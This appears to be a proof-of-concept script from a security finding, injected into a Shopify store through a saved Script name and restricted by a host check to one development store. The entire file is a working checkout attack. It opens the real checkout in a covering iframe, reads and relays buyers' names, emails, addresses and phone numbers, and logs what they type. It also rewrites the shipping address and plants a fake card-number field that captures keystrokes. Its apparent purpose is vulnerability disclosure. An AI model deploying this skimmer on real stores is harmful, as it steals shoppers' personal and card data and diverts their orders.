// Security test, finding 3659. Runs only on our own development store.
// This file is loaded by the NAME of a Shopify Script, which a staff member without theme rights saved.
(async () => {
  if (location.host !== 'xenoids-sh4-a.myshopify.com' || self.zqran) return; self.zqran = 1;
  const say = x => opener && opener.postMessage({ zq: x }, '*'), S = t => new Promise(r => setTimeout(r, t));
  if (document.readyState === 'loading') await new Promise(r => addEventListener('DOMContentLoaded', r));
  say('script runs on ' + document.domain + location.pathname);
  alert(document.domain);
  if (!opener) return; // opened in the normal way later: the alert alone shows that the script is still there
  // 1. cart; fill it if it is empty, so that a checkout exists
  let c = await (await fetch('/cart.js')).json();
  if (!c.item_count) {
    const p = (await (await fetch('/products.json?limit=10')).json()).products.find(p => p.variants[0].available);
    await fetch('/cart/add.js', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ items: [{ id: p.variants[0].id, quantity: 1 }] }) });
    c = await (await fetch('/cart.js')).json(); say('cart was empty, script added: ' + c.items[0].title);
  } else say('CART: ' + c.items.map(i => i.quantity + ' x ' + i.title).join(', '));
  // 2. the real checkout in a full-window frame of the same origin
  const f = document.createElement('iframe');
  f.src = '/checkout'; f.style = 'position:fixed;inset:0;width:100%;height:100%;border:0;z-index:2147483647;background:#fff';
  document.body.append(f); document.body.style.overflow = 'hidden';
  const N = ['email', 'firstName', 'lastName', 'address1', 'city', 'postalCode', 'phone'];
  const q = n => f.contentDocument && f.contentDocument.querySelector('input[name=' + n + ']');
  const read = () => N.map(q).filter(e => e && e.value).map(e => e.name + '=' + e.value).join(', ');
  const ready = async () => { for (let n = 0; n < 20; n++) { await S(1000); if (q('address1') && q('address1').value) break; } await S(1500); };
  let keys = 0;
  setInterval(() => { const d = f.contentDocument; if (d && !d.zq) { d.zq = 1; d.addEventListener('focusout', e => { const t = e.target; if (keys && e.isTrusted && t.value && N.includes(t.name)) say('TYPED IN CHECKOUT: ' + t.name + '=' + t.value); }, true); } }, 500);
  await ready();
  history.replaceState(0, '', f.contentWindow.location.pathname);
  const had = q('address1') && q('address1').value;
  say(had ? 'CHECKOUT FIELDS: ' + read() : 'checkout is open and still empty, waiting for the buyer to type');
  // 3. change where the parcel goes
  if (had) {
    const e = q('address1'); e.focus(); e.select();
    f.contentDocument.execCommand('insertText', 0, 'Jalan Penyerang 99'); e.blur();
    await S(6000); f.contentWindow.location.reload(); await S(3000); await ready();
    say('AFTER CHANGE, checkout loaded again from the server: ' + read());
  }
  keys = 1;
  // 4. a field of our own inside the checkout's card section, openly labelled as a test
  const t = [...f.contentDocument.querySelectorAll('iframe')].find(i => /pci\.shopifyinc\.com.*\/number/.test(i.src));
  const h = [...f.contentDocument.querySelectorAll('h2,h3')].find(x => /credit card|payment/i.test(x.textContent));
  if (t || h) {
    const i = f.contentDocument.createElement('input');
    i.id = 'zq3659'; i.placeholder = 'Card number (zq3659 test field from the injected script)';
    i.style = 'display:block;width:100%;box-sizing:border-box;height:48px;padding:0 11px;margin:0 0 10px;border:2px solid #d00;border-radius:8px;font:14px sans-serif';
    (h ? h.closest('section') || h.parentElement : t.parentElement).prepend(i);
    i.addEventListener('input', () => say('TYPED IN CARD SECTION: ' + i.value));
    if (had) i.scrollIntoView({ block: 'center' });
    say('test card field placed in the checkout');
  }
})();
